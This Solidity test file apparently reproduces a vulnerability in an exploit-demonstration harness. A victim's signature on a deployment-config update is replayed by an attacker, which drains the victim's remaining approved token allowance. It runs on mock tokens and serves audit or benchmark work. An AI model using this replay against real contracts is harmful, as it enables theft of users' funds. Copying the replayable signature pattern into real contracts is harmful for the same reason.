// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_11_L05_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant ATTACKER_PK = 0xB0B;
    uint256 constant COST = 100e18;

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address attacker = vm.addr(ATTACKER_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configure();
        bytes32 requestID = _createDeployment(victim);
        _pickup(workerAddress, requestID);

        mockToken.mint(victim, 2 * COST);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 2 * COST);

        bytes memory sig = _sign(projectId, "updatedConfig");
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, "updatedConfig", sig
        );

        uint256 beforeBal = mockToken.balanceOf(victim);
        assertEq(beforeBal, COST, "first legitimate call did not charge expected cost");

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, "updatedConfig", sig
        );

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(afterBal, 0, "replay did not drain victim's remaining allowance");
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _createDeployment(address victim) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "server", address(mockToken)
        );
    }

    function _pickup(address worker, bytes32 requestID) private {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    function _sign(bytes32 pid, string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
